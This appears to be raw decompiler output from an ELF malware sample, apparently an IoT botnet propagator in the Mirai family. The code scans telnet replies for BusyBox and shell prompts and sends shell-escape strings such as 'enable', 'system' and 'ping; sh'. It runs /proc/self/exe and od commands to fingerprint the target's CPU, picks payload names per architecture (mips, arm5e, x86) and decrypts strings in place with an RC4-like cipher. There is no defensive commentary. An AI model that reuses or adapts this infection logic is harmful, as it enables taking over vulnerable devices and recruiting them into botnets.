  if (pcVar71 == (char *)0xfffffffa) goto LAB_00055804;
LAB_00051200:
  if ((uint *)0x2 < puVar28) {
    pcVar71 = (char *)((int)puVar28 + -3);
    pcVar80 = (char *)0x0;
    do {
      pcVar87 = pcVar93 + (int)pcVar80;
      cVar74 = pcVar87[0x1c];
      bVar104 = cVar74 == 'v';
      if (bVar104) {
        cVar74 = pcVar87[0x1d];
      }
      if ((bVar104 && cVar74 == '4') && (pcVar87[0x1e] == 'l')) {
        if (pcVar80 != (char *)0xfffffffc) {
          *puVar63 = 4;
        }
        break;
      }
      pcVar80 = pcVar80 + 1;
    } while (pcVar80 <= pcVar71);
    pcVar80 = (char *)0x0;
    do {
      pcVar87 = pcVar93 + (int)pcVar80;
      cVar74 = pcVar87[0x1c];
      bVar104 = cVar74 == 'v';
      if (bVar104) {
        cVar74 = pcVar87[0x1d];
      }
      if ((bVar104 && cVar74 == '5') && (pcVar87[0x1e] == 'l')) {
        if (pcVar80 != (char *)0xfffffffc) {
          *puVar63 = 5;
        }
        break;
      }
      pcVar80 = pcVar80 + 1;
    } while (pcVar80 <= pcVar71);
    pcVar80 = (char *)0x0;
    do {
      pcVar87 = pcVar93 + (int)pcVar80;
      cVar74 = pcVar87[0x1c];
      bVar104 = cVar74 == 'v';
      if (bVar104) {
        cVar74 = pcVar87[0x1d];
      }
      if ((bVar104 && cVar74 == '6') && (pcVar87[0x1e] == 'l')) {
        if (pcVar80 != (char *)0xfffffffc) {
          *puVar63 = 6;
        }
        break;
      }
      pcVar80 = pcVar80 + 1;
    } while (pcVar80 <= pcVar71);
    pcVar80 = (char *)0x0;
    do {
      pcVar87 = pcVar93 + (int)pcVar80;
      cVar74 = pcVar87[0x1c];
      bVar104 = cVar74 == 'v';
      if (bVar104) {
        cVar74 = pcVar87[0x1d];
      }
      if ((bVar104 && cVar74 == '7') && (pcVar87[0x1e] == 'l')) {
        if (pcVar80 != (char *)0xfffffffc) {
          *puVar63 = 7;
        }
        break;
      }
      pcVar80 = pcVar80 + 1;
    } while (pcVar80 <= pcVar71);
  }
  if ((int)local_19bc < 1) goto LAB_00055804;
  iVar32 = FUN_00056380(puVar52);
  puVar28 = DAT_0009224c;
  if (iVar32 == 0) {
    if (-1 < (int)*puVar52) {
      FUN_0006b6d4();
    }
    if (*puVar65 < 3) {
      iVar32 = (&DAT_00091e08)[*puVar65 * 9];
      if (0 < iVar32) {
        (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
      }
    }
    *puVar59 = 0;
    *puVar65 = 0xffffffff;
    *puVar58 = 0;
    if (*puVar57 != 0) {
      thunk_FUN_000623e0();
      *puVar57 = 0;
      *puVar56 = 0;
      *puVar79 = 0;
    }
    uVar102 = *puVar61;
joined_r0x000550d4:
    if (uVar102 != 0) {
      thunk_FUN_000623e0();
      *puVar61 = 0;
      *pbVar55 = 0;
    }
    *puVar52 = 0xffffffff;
LAB_00054e58:
    *puVar76 = 0;
    goto LAB_00054130;
  }
  if (*(char *)((int)DAT_0009224c + 0x17e) != '\0') {
    FUN_0003b4d0(&local_1278);
    pbVar100 = (byte *)puVar28[0x5e];
    uVar102 = (uint)(ushort)puVar28[0x5f];
    FUN_00037950(&local_278,&local_1278,0x100);
    if (uVar102 != 0) {
      iVar32 = 0;
      uVar98 = 0;
      iVar33 = 0;
      uVar97 = 1;
      do {
        uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
        iVar32 = (iVar32 + 1) % 0x100;
        bVar50 = *(byte *)((int)&local_278 + iVar32);
        uVar98 = bVar50 + uVar98;
        sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        bVar2 = *(byte *)((int)&local_278 + iVar34);
        *(undefined1 *)((int)&local_278 + iVar32) =
             *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
        iVar33 = (uint)bVar2 + iVar33;
        *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
        if (-1 < (int)uVar97) {
          uVar75 = uVar97 >> 0x1f | uVar97 << 1;
        }
        uVar102 = uVar102 - 1;
        uVar78 = *(byte *)((int)&local_278 +
                          ((uint)*(byte *)((int)&local_278 + (iVar33 + uVar98 & 0xff)) +
                           (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^ uVar75;
        uVar97 = uVar78 & 0xff;
        *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^ ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
        pbVar100 = pbVar100 + 1;
        uVar97 = uVar75;
      } while (uVar102 != 0);
    }
    *(char *)((int)puVar28 + 0x17e) = '\0';
  }
  uVar102 = puVar28[0x5e];
  uVar97 = *puVar52;
  uVar72 = FUN_0006a0a8(uVar102);
  FUN_00064a14(uVar97,uVar102,uVar72);
  FUN_00064a14(*puVar52,"\r\n",2);
  puVar28 = DAT_0009224c;
  if (*(char *)((int)DAT_0009224c + 0x17e) == '\0') {
    FUN_0003b4d0(&local_1278);
    pbVar100 = (byte *)puVar28[0x5e];
    uVar102 = (uint)(ushort)puVar28[0x5f];
    FUN_00037950(&local_278,&local_1278,0x100);
    if (uVar102 != 0) {
      iVar32 = 0;
      bVar50 = 0;
      cVar74 = '\0';
      uVar97 = 1;
      do {
        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
        iVar32 = (iVar32 + 1) % 0x100;
        cVar3 = *(char *)((int)&local_278 + iVar32);
        bVar50 = cVar3 + bVar50;
        sVar1 = (short)iVar32 + (ushort)bVar50;
        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar4 = *(char *)((int)&local_278 + iVar33);
        *(undefined1 *)((int)&local_278 + iVar32) = *(undefined1 *)((int)&local_278 + (uint)bVar50);
        cVar74 = cVar4 + cVar74;
        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
        if (-1 < (int)uVar97) {
          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
        }
        uVar102 = uVar102 - 1;
        uVar75 = *(byte *)((int)&local_278 +
                          ((uint)*(byte *)((int)&local_278 + (uint)(byte)(cVar74 + bVar50)) +
                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^ uVar98;
        uVar97 = uVar75 & 0xff;
        *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^ ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
        pbVar100 = pbVar100 + 1;
        uVar97 = uVar98;
      } while (uVar102 != 0);
    }
    *(char *)((int)puVar28 + 0x17e) = '\x01';
  }
  uVar102 = 0xb;
LAB_000540fc:
  *puVar76 = uVar102;
  goto LAB_00054130;
code_r0x00050810:
  if (pcVar71 == (char *)0xfffffff9) goto LAB_00055804;
  if (1 < (int)puVar28) {
    iVar33 = 0;
    iVar34 = 1;
    iVar32 = 0;
    do {
      uVar97 = (uint)*(byte *)((int)puVar96 + iVar32 + 0x1c);
      uVar98 = (uint)*(byte *)((int)puVar96 + iVar34 + 0x1c);
      uVar102 = uVar97 - 0x30;
      if (9 < uVar102) {
        if (uVar97 - 0x61 < 6) {
          uVar102 = uVar97 - 0x57;
        }
        else {
          uVar102 = 0xffffffff;
          if (uVar97 - 0x41 < 6) {
            uVar102 = uVar97 - 0x37;
          }
        }
      }
      uVar97 = uVar98 - 0x30;
      if (9 < uVar97) {
        if (uVar98 - 0x61 < 6) {
          uVar97 = uVar98 - 0x57;
        }
        else {
          uVar97 = 0xffffffff;
          if (uVar98 - 0x41 < 6) {
            uVar97 = uVar98 - 0x37;
          }
        }
      }
      if (-1 < (int)uVar102 && -1 < (int)uVar97) {
        *(byte *)((int)&local_1278 + iVar33) = (byte)uVar97 | (byte)(uVar102 << 4);
        iVar33 = iVar33 + 1;
        iVar32 = iVar34;
      }
      iVar34 = iVar32 + 2;
    } while ((iVar34 < (int)puVar28) && (iVar32 = iVar32 + 1, iVar33 < 0x40));
    if (3 < iVar33) {
      iVar32 = 0;
      do {
        if (*(char *)((int)&local_1278 + iVar32) == '\x7f') {
          cVar74 = local_1270[iVar32 + -7];
          bVar104 = cVar74 == 'E';
          if (bVar104) {
            cVar74 = local_1270[iVar32 + -6];
          }
          if ((bVar104 && cVar74 == 'L') && (local_1270[iVar32 + -5] == 'F')) goto code_r0x00051564;
        }
        iVar32 = iVar32 + 1;
        if (iVar33 + -3 == iVar32) break;
      } while( true );
    }
  }
joined_r0x00055f50:
  if (puVar28 < (uint *)0x9) goto LAB_00055804;
  pcVar71 = (char *)0x0;
  goto LAB_00055e0c;
code_r0x00051564:
  if (iVar32 + 0x13 < iVar33) {
    cVar74 = local_1270[iVar32 + -3];
    cVar3 = local_1270[iVar32 + -4];
    uVar22 = *(ushort *)((int)&local_1268 + iVar32 + 2);
    uVar102 = (uint)uVar22;
    *(char *)((int)puVar96 + 0x41e) = cVar74;
    *(char *)((int)puVar96 + 0x41f) = cVar3;
    if (cVar74 == '\x02') {
      uVar102 = (uVar102 << 0x18 | (uint)(uVar22 >> 8) << 0x10) >> 0x10;
    }
    *(ushort *)puVar42 = (ushort)uVar102;
    if ((uVar102 == 0 || uVar102 == 3) || (cVar74 == '\0')) {
      if (-1 < (int)*puVar52) {
        FUN_0006b6d4();
      }
      if (*puVar65 < 3) {
        iVar32 = (&DAT_00091e08)[*puVar65 * 9];
        if (0 < iVar32) {
          (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
        }
      }
      *puVar59 = 0;
      *puVar65 = 0xffffffff;
      *puVar58 = 0;
      if (*puVar57 != 0) {
        thunk_FUN_000623e0();
        *puVar57 = 0;
        *puVar56 = 0;
        *puVar79 = 0;
      }
      if (*puVar61 != 0) {
        thunk_FUN_000623e0();
        *puVar61 = 0;
        *pbVar55 = 0;
      }
      puVar28 = (uint *)*puVar90;
      *puVar52 = 0xffffffff;
      *puVar76 = 0;
    }
    else {
      if (-1 < (int)*puVar52) {
        FUN_0006b6d4();
      }
      if (*puVar65 < 3) {
        iVar32 = (&DAT_00091e08)[*puVar65 * 9];
        if (0 < iVar32) {
          (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
        }
      }
      *puVar59 = 0;
      *puVar65 = 0xffffffff;
      *puVar58 = 0;
      if (*puVar57 != 0) {
        thunk_FUN_000623e0();
        *puVar57 = 0;
        *puVar56 = 0;
        *puVar79 = 0;
      }
      *puVar52 = 0xffffffff;
      *puVar76 = 0;
                    /* WARNING: Ignoring partial resolution of indirect */
      local_270._0_4_ = 0;
      if (*puVar52 != 0xffffffff) {
        FUN_0006b6d4();
      }
      uVar102 = FUN_00064b78(2,1,0);
      *puVar52 = uVar102;
      uVar19 = DAT_000519e8;
      uVar107 = DAT_000519e0;
      if (uVar102 != 0xffffffff) {
        *puVar90 = 0;
        *puVar57 = 0;
        *puVar59 = 0;
        *puVar58 = 0;
        *puVar65 = 0xffffffff;
        *(char *)puVar43 = '\0';
        *(undefined8 *)puVar56 = uVar107;
        *(undefined8 *)(puVar96 + 0x10c) = uVar19;
        FUN_00069918(puVar68,0,0x400);
        *pcVar54 = '\0';
        uVar97 = FUN_00061e18(uVar102,3,0);
        FUN_00061e18(uVar102,4,uVar97 | 0x800);
        *puVar76 = 1;
        uVar102 = *puVar52;
        *puVar67 = DAT_000922b8;
        local_278 = CONCAT44(*puVar62,CONCAT22((ushort)*puVar66,2));
        FUN_000646ac(uVar102);
      }
      FUN_0005726c(puVar52,0);
      local_19bc = (uint *)*puVar90;
      puVar28 = local_19bc;
      if (0 < (int)local_19bc) {
        *pcVar60 = '\0';
        *(undefined1 *)(*puVar61 + 0x198) = 1;
        goto LAB_00054130;
      }
    }
  }
  goto joined_r0x00055f50;
LAB_00055e0c:
  do {
    pcVar80 = pcVar93 + (int)pcVar71;
    cVar74 = pcVar80[0x1c];
    bVar104 = cVar74 == 'n';
    if (bVar104) {
      cVar74 = pcVar80[0x1d];
    }
    if (bVar104 && cVar74 == 'o') {
      cVar74 = pcVar80[0x1e];
      bVar104 = cVar74 == 't';
      if (bVar104) {
        cVar74 = pcVar80[0x1f];
      }
      if (bVar104 && cVar74 == ' ') {
        cVar74 = pcVar80[0x20];
        bVar104 = cVar74 == 'f';
        if (bVar104) {
          cVar74 = pcVar80[0x21];
        }
        if (bVar104 && cVar74 == 'o') {
          cVar74 = pcVar80[0x22];
          bVar104 = cVar74 == 'u';
          if (bVar104) {
            cVar74 = pcVar80[0x23];
          }
          if ((bVar104 && cVar74 == 'n') && (pcVar80[0x24] == 'd')) {
            if (pcVar71 != (char *)0xfffffff6) goto LAB_00055f1c;
            break;
          }
        }
      }
    }
    pcVar71 = pcVar71 + 1;
  } while (pcVar71 <= (char *)((int)puVar28 + -9));
  if ((uint *)0xb < puVar28) {
    puVar94 = (uint *)0x0;
    do {
      pcVar71 = pcVar93 + (int)puVar94;
      if (pcVar71[0x1c] == 'N') {
        cVar74 = pcVar71[0x1d];
        bVar104 = cVar74 == 'o';
        if (bVar104) {
          cVar74 = pcVar71[0x1e];
        }
        if (bVar104 && cVar74 == ' ') {
          cVar74 = pcVar71[0x1f];
          bVar104 = cVar74 == 's';
          if (bVar104) {
            cVar74 = pcVar71[0x20];
          }
          if (bVar104 && cVar74 == 'u') {
            cVar74 = pcVar71[0x21];
            bVar104 = cVar74 == 'c';
            if (bVar104) {
              cVar74 = pcVar71[0x22];
            }
            if (bVar104 && cVar74 == 'h') {
              cVar74 = pcVar71[0x23];
              bVar104 = cVar74 == ' ';
              if (bVar104) {
                cVar74 = pcVar71[0x24];
              }
              if (bVar104 && cVar74 == 'f') {
                cVar74 = pcVar71[0x25];
                bVar104 = cVar74 == 'i';
                if (bVar104) {
                  cVar74 = pcVar71[0x26];
                }
                if ((bVar104 && cVar74 == 'l') && (pcVar71[0x27] == 'e')) {
                  if (puVar94 != (uint *)0xfffffff3) goto LAB_00055f1c;
                  break;
                }
              }
            }
          }
        }
      }
      puVar94 = (uint *)((int)puVar94 + 1);
    } while (puVar94 <= puVar28 + -3);
  }
LAB_00055804:
  uVar102 = *puVar76;
joined_r0x00055130:
  if (uVar102 < 2) goto LAB_0004f918;
  goto LAB_0004fbdc;
LAB_00055f1c:
  FUN_00064a14(*puVar52,
               "/bin/busybox cat /proc/self/exe 2>/dev/null||cat /proc/self/exe 2>/dev/null\r\n",
               0x4d);
  uVar102 = 8;
  *puVar76 = 8;
  goto joined_r0x00055130;
LAB_00055f58:
  if (*pcVar54 == '\0') {
    *pcVar54 = '\x01';
    FUN_00064a14(*puVar52,
                 "od -An -tx1 -N24 /bin/busybox 2>/dev/null||od -An -tx1 -N24 /bin/sh 2>/dev/null||hexdump -C -n24 /bin/busybox 2>/dev/null;echo A\'\'H_DONE\r\n"
                 ,0x8a);
    *puVar76 = 9;
    goto LAB_0004fbdc;
  }
  if (-1 < (int)*puVar52) {
    FUN_0006b6d4();
  }
  uVar102 = *puVar65;
  goto joined_r0x000561a0;
LAB_000550dc:
  iVar33 = 0;
  do {
    if (*(int *)(*piVar45 + iVar33 * 4) != 0) {
      thunk_FUN_000623e0();
      iVar32 = piVar45[1];
      *(undefined4 *)(*piVar45 + iVar33 * 4) = 0;
    }
    iVar33 = iVar33 + 1;
  } while (iVar33 < iVar32);
LAB_0005556c:
  if (*piVar45 != 0) {
    thunk_FUN_000623e0();
  }
  thunk_FUN_000623e0(piVar45);
  bVar50 = *pbVar55;
  uVar102 = *puVar52;
  bVar2 = *(byte *)(*puVar61 + 0x198);
  *pbVar55 = bVar50 + 1;
  if ((byte)(bVar50 + 1) == bVar2) {
    puVar28 = (uint *)0x0;
    if (-1 < (int)uVar102) {
      FUN_0006b6d4();
    }
    if (*puVar65 < 3) {
      iVar32 = (&DAT_00091e08)[*puVar65 * 9];
      if (0 < iVar32) {
        (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
      }
    }
    *puVar59 = 0;
    *puVar65 = 0xffffffff;
    *puVar58 = 0;
    if (*puVar57 != 0) {
      thunk_FUN_000623e0();
      *puVar57 = 0;
      *puVar56 = 0;
      *puVar79 = 0;
    }
    if (*puVar61 != 0) {
      thunk_FUN_000623e0();
      *puVar61 = 0;
      *pbVar55 = 0;
    }
    *puVar52 = 0xffffffff;
    *puVar76 = 0;
  }
  else {
    puVar28 = (uint *)0x0;
    if (-1 < (int)uVar102) {
      FUN_0006b6d4();
      *puVar52 = 0xfffffffe;
    }
    if (*puVar65 < 3) {
      iVar32 = (&DAT_00091e08)[*puVar65 * 9];
      if (0 < iVar32) {
        (&DAT_00091e08)[*puVar65 * 9] = iVar32 + -1;
      }
    }
    *puVar59 = 0;
    *puVar65 = 0xffffffff;
    *puVar58 = 0;
    if (*puVar57 != 0) {
      thunk_FUN_000623e0();
      *puVar57 = 0;
      *puVar56 = 0;
      *puVar79 = 0;
    }
    *puVar52 = 0xffffffff;
    *puVar76 = 0;
    local_1270[0] = '\0';
    local_126c = 0;
    if (*puVar52 != 0xffffffff) {
      FUN_0006b6d4();
    }
    uVar102 = FUN_00064b78(2,1,0);
    *puVar52 = uVar102;
    uVar19 = DAT_00055a08;
    uVar107 = DAT_00055a00;
    if (uVar102 != 0xffffffff) {
      *puVar90 = 0;
      *puVar57 = 0;
      *puVar59 = 0;
      *puVar58 = 0;
      *puVar65 = 0xffffffff;
      *(char *)puVar43 = '\0';
      *(undefined8 *)puVar56 = uVar107;
      *(undefined8 *)(puVar96 + 0x10c) = uVar19;
      FUN_00069918(puVar68,0,0x400);
      *pcVar54 = '\0';
      uVar97 = FUN_00061e18(uVar102,3,0);
      FUN_00061e18(uVar102,4,uVar97 | 0x800);
      *puVar76 = 1;
      uVar102 = *puVar52;
      *puVar67 = DAT_000922b8;
      local_1278._2_6_ = (uint6)(ushort)*puVar66;
      local_1278 = CONCAT62(local_1278._2_6_,2);
      local_1278 = CONCAT44(*puVar62,(uint)local_1278);
      FUN_000646ac(uVar102,&local_1278);
    }
  }
  goto LAB_00055804;
LAB_00053d68:
  do {
    pcVar80 = pcVar93 + (int)pcVar71;
    cVar74 = pcVar80[0x1c];
    bVar104 = cVar74 == 'B';
    if (bVar104) {
      cVar74 = pcVar80[0x1d];
    }
    if (bVar104 && cVar74 == 'u') {
      cVar74 = pcVar80[0x1e];
      bVar104 = cVar74 == 's';
      if (bVar104) {
        cVar74 = pcVar80[0x1f];
      }
      if (bVar104 && cVar74 == 'y') {
        cVar74 = pcVar80[0x20];
        bVar104 = cVar74 == 'B';
        if (bVar104) {
          cVar74 = pcVar80[0x21];
        }
        if ((bVar104 && cVar74 == 'o') && (pcVar80[0x22] == 'x')) {
          local_19bc = (uint *)(pcVar71 + 7);
          if (pcVar71 != (char *)0xfffffff8) goto LAB_00053e44;
          break;
        }
      }
    }
    pcVar71 = pcVar71 + 1;
  } while (pcVar71 <= (char *)((int)puVar91 + -7));
  if ((uint *)0xd < puVar91) {
    pcVar71 = (char *)0x0;
    do {
      pcVar80 = pcVar93 + (int)pcVar71;
      if (pcVar80[0x1c] == 'b') {
        cVar74 = pcVar80[0x1d];
        bVar104 = cVar74 == 'u';
        if (bVar104) {
          cVar74 = pcVar80[0x1e];
        }
        if (bVar104 && cVar74 == 'i') {
          cVar74 = pcVar80[0x1f];
          bVar104 = cVar74 == 'l';
          if (bVar104) {
            cVar74 = pcVar80[0x20];
          }
          if (bVar104 && cVar74 == 't') {
            cVar74 = pcVar80[0x21];
            bVar104 = cVar74 == '-';
            if (bVar104) {
              cVar74 = pcVar80[0x22];
            }
            if (bVar104 && cVar74 == 'i') {
              cVar74 = pcVar80[0x23];
              bVar104 = cVar74 == 'n';
              if (bVar104) {
                cVar74 = pcVar80[0x24];
              }
              if (bVar104 && cVar74 == ' ') {
                cVar74 = pcVar80[0x25];
                bVar104 = cVar74 == 's';
                if (bVar104) {
                  cVar74 = pcVar80[0x26];
                }
                if (bVar104 && cVar74 == 'h') {
                  cVar74 = pcVar80[0x27];
                  bVar104 = cVar74 == 'e';
                  if (bVar104) {
                    cVar74 = pcVar80[0x28];
                  }
                  if ((bVar104 && cVar74 == 'l') && (pcVar80[0x29] == 'l')) {
                    local_19bc = (uint *)(pcVar71 + 0xe);
                    if (pcVar71 != (char *)0xfffffff1) goto LAB_00053e44;
                    break;
                  }
                }
              }
            }
          }
        }
      }
      pcVar71 = pcVar71 + 1;
    } while (pcVar71 <= (char *)((int)puVar91 + -0xe));
  }
  if ((uint *)0x7 < puVar91) {
    puVar94 = (uint *)0x0;
    do {
      pcVar71 = pcVar93 + (int)puVar94;
      if (pcVar71[0x1c] == 'b') {
        cVar74 = pcVar71[0x1d];
        bVar104 = cVar74 == 'u';
        if (bVar104) {
          cVar74 = pcVar71[0x1e];
        }
        if (bVar104 && cVar74 == 'i') {
          cVar74 = pcVar71[0x1f];
          bVar104 = cVar74 == 'l';
          if (bVar104) {
            cVar74 = pcVar71[0x20];
          }
          if (bVar104 && cVar74 == 't') {
            cVar74 = pcVar71[0x21];
            bVar104 = cVar74 == '-';
            if (bVar104) {
              cVar74 = pcVar71[0x22];
            }
            if ((bVar104 && cVar74 == 'i') && (pcVar71[0x23] == 'n')) {
              local_19bc = puVar94 + 2;
              if (puVar94 != (uint *)0xfffffff7) goto LAB_00053e44;
              break;
            }
          }
        }
      }
      puVar94 = (uint *)((int)puVar94 + 1);
    } while (puVar94 <= puVar91 + -2);
  }
  if ((uint *)0x6 < puVar91) {
    pcVar71 = (char *)0x0;
    do {
      pcVar80 = pcVar93 + (int)pcVar71;
      cVar74 = pcVar80[0x1c];
      bVar104 = cVar74 == '/';
      if (bVar104) {
        cVar74 = pcVar80[0x1d];
      }
      if (bVar104 && cVar74 == 'b') {
        cVar74 = pcVar80[0x1e];
        bVar104 = cVar74 == 'i';
        if (bVar104) {
          cVar74 = pcVar80[0x1f];
        }
        if (bVar104 && cVar74 == 'n') {
          cVar74 = pcVar80[0x20];
          bVar104 = cVar74 == '/';
          if (bVar104) {
            cVar74 = pcVar80[0x21];
          }
          if ((bVar104 && cVar74 == 's') && (pcVar80[0x22] == 'h')) goto code_r0x00053e38;
        }
      }
      pcVar71 = pcVar71 + 1;
      if ((char *)((int)puVar91 + -7) < pcVar71) break;
    } while( true );
  }
  goto LAB_00055804;
code_r0x00053e38:
  local_19bc = (uint *)(pcVar71 + 7);
  if (pcVar71 == (char *)0xfffffff8) goto LAB_00055804;
LAB_00053e44:
  if ((int)local_19bc < 1) goto LAB_00055804;
  FUN_00064a14(*puVar52,"sh\r\nshell\r\nenable\r\nsystem\r\nping; sh\r\n\r\n",0x27);
  puVar28 = DAT_0009224c;
  if (*(char *)((int)DAT_0009224c + 0x17e) != '\0') {
    FUN_0003b4d0(&local_1278);
    pbVar100 = (byte *)puVar28[0x5e];
    uVar102 = (uint)(ushort)puVar28[0x5f];
    FUN_00037950(&local_278,&local_1278,0x100);
    if (uVar102 != 0) {
      iVar32 = 0;
      uVar98 = 0;
      iVar33 = 0;
      uVar97 = 1;
      do {
        uVar75 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
        iVar32 = (iVar32 + 1) % 0x100;
        bVar50 = *(byte *)((int)&local_278 + iVar32);
        uVar98 = bVar50 + uVar98;
        sVar1 = (short)iVar32 + ((ushort)uVar98 & 0xff);
        iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        bVar2 = *(byte *)((int)&local_278 + iVar34);
        *(undefined1 *)((int)&local_278 + iVar32) =
             *(undefined1 *)((int)&local_278 + (uVar98 & 0xff));
        iVar33 = (uint)bVar2 + iVar33;
        *(byte *)((int)&local_278 + (uVar98 & 0xff)) = bVar50;
        if (-1 < (int)uVar97) {
          uVar75 = uVar97 >> 0x1f | uVar97 << 1;
        }
        uVar102 = uVar102 - 1;
        uVar78 = *(byte *)((int)&local_278 +
                          ((uint)*(byte *)((int)&local_278 + (iVar33 + uVar98 & 0xff)) +
                           (uint)*(byte *)((int)&local_278 + iVar34) & 0xff)) ^ uVar75;
        uVar97 = uVar78 & 0xff;
        *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^ ((byte)(uVar78 << 3) | (byte)(uVar97 >> 5));
        pbVar100 = pbVar100 + 1;
        uVar97 = uVar75;
      } while (uVar102 != 0);
    }
    *(char *)((int)puVar28 + 0x17e) = '\0';
  }
  uVar102 = puVar28[0x5e];
  uVar97 = *puVar52;
  uVar72 = FUN_0006a0a8(uVar102);
  FUN_00064a14(uVar97,uVar102,uVar72);
  FUN_00064a14(*puVar52,"\r\n",2);
  puVar28 = DAT_0009224c;
  if (*(char *)((int)DAT_0009224c + 0x17e) == '\0') {
    FUN_0003b4d0(&local_1278);
    pbVar100 = (byte *)puVar28[0x5e];
    uVar102 = (uint)(ushort)puVar28[0x5f];
    FUN_00037950(&local_278,&local_1278,0x100);
    if (uVar102 != 0) {
      iVar32 = 0;
      bVar50 = 0;
      cVar74 = '\0';
      uVar97 = 1;
      do {
        uVar98 = (uVar97 >> 0x1f | uVar97 << 1) ^ 0xd800a4;
        iVar32 = (iVar32 + 1) % 0x100;
        cVar3 = *(char *)((int)&local_278 + iVar32);
        bVar50 = cVar3 + bVar50;
        sVar1 = (short)iVar32 + (ushort)bVar50;
        iVar33 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        cVar4 = *(char *)((int)&local_278 + iVar33);
        *(undefined1 *)((int)&local_278 + iVar32) = *(undefined1 *)((int)&local_278 + (uint)bVar50);
        cVar74 = cVar4 + cVar74;
        *(char *)((int)&local_278 + (uint)bVar50) = cVar3;
        if (-1 < (int)uVar97) {
          uVar98 = uVar97 >> 0x1f | uVar97 << 1;
        }
        uVar102 = uVar102 - 1;
        uVar75 = *(byte *)((int)&local_278 +
                          ((uint)*(byte *)((int)&local_278 + (uint)(byte)(cVar74 + bVar50)) +
                           (uint)*(byte *)((int)&local_278 + iVar33) & 0xff)) ^ uVar98;
        uVar97 = uVar75 & 0xff;
        *pbVar100 = *pbVar100 ^ (byte)(uVar97 >> 4) ^ ((byte)(uVar75 << 3) | (byte)(uVar97 >> 5));
        pbVar100 = pbVar100 + 1;
        uVar97 = uVar98;
      } while (uVar102 != 0);
    }
    *(char *)((int)puVar28 + 0x17e) = '\x01';
  }
  uVar102 = 6;
  goto LAB_000540fc;
}

// ---------------------------------------------------------
// Function: FUN_00056380 @ 00056380
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

undefined4 FUN_00056380(int param_1)

{
  char cVar1;
  char cVar2;
  short sVar3;
  int iVar4;
  uint uVar5;
  uint uVar6;
  int iVar7;
  undefined4 uVar8;
  char *pcVar9;
  char *pcVar10;
  uint uVar11;
  int iVar12;
  byte bVar13;
  char *pcVar14;
  int iVar15;
  char cVar16;
  char *pcVar17;
  byte *pbVar18;
  uint uVar19;
  bool bVar20;
  undefined2 local_24c;
  undefined2 local_24a;
  undefined4 local_248;
  undefined4 local_244;
  undefined4 local_240;
  undefined4 local_23c;
  undefined8 local_238 [32];
  undefined1 auStack_138 [276];
  
  iVar7 = DAT_00091e00;
  sVar3 = *(short *)(param_1 + 0x41c);
  pcVar17 = "x86";
  switch(sVar3) {
  case 3:
    break;
  case 8:
    pcVar17 = "mpsl";
    if (*(char *)(param_1 + 0x41e) == '\x02') {
      pcVar17 = "mips";
    }
    break;
  case 0x14:
    pcVar17 = "ppc";
    break;
  case 0x28:
    uVar19 = *(int *)(param_1 + 0x420) - 4;
    if (uVar19 < 4) {
      pcVar17 = (&PTR_s_arm4o_00026ac0)[uVar19];
    }
    else {
      pcVar17 = "arm5o";
    }
    break;
  default:
    if (sVar3 == 0x3e) {
      pcVar17 = "x64";
      break;
    }
    if (sVar3 == 0xb7) {
      pcVar17 = "arm64";
      break;
    }
  case 4:
  case 5:
  case 6:
  case 7:
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x15:
  case 0x16:
  case 0x17:
  case 0x18:
  case 0x19:
  case 0x1a:
  case 0x1b:
  case 0x1c:
  case 0x1d:
  case 0x1e:
  case 0x1f:
  case 0x20:
  case 0x21:
  case 0x22:
  case 0x23:
  case 0x24:
  case 0x25:
  case 0x26:
  case 0x27:
    pcVar17 = "arm5e";
  }
  if ((DAT_00091e00 == 0) || (iVar4 = FUN_00069db4(&DAT_00091de8,pcVar17), iVar4 != 0)) {
    iVar7 = DAT_00091e24;
    if ((DAT_00091e24 == 0) || (iVar4 = FUN_00069db4(&DAT_00091e0c,pcVar17), iVar4 != 0)) {
      iVar7 = DAT_00091e48;
      if ((DAT_00091e48 == 0) || (iVar4 = FUN_00069db4(&DAT_00091e30,pcVar17), iVar4 != 0)) {
        iVar7 = DAT_0009224c;
        if (*(char *)(DAT_0009224c + 0x1e) != '\0') {
          FUN_0003b4d0(auStack_138);
          uVar19 = (uint)*(ushort *)(iVar7 + 0x1c);
          pbVar18 = *(byte **)(iVar7 + 0x18);
          FUN_00037950(local_238,auStack_138,0x100);
          if (uVar19 != 0) {
            iVar4 = 0;
            bVar13 = 0;
            cVar16 = '\0';
            uVar5 = 1;
            do {
              iVar4 = (iVar4 + 1) % 0x100;
              cVar1 = *(char *)((int)local_238 + iVar4);
              bVar13 = cVar1 + bVar13;
              sVar3 = (short)iVar4 + (ushort)bVar13;
              iVar15 = (int)(short)(sVar3 - (sVar3 + ((ushort)(sVar3 >> 0xf) >> 7 & 0xff) & 0xff00))
              ;
              cVar2 = *(char *)((int)local_238 + iVar15);
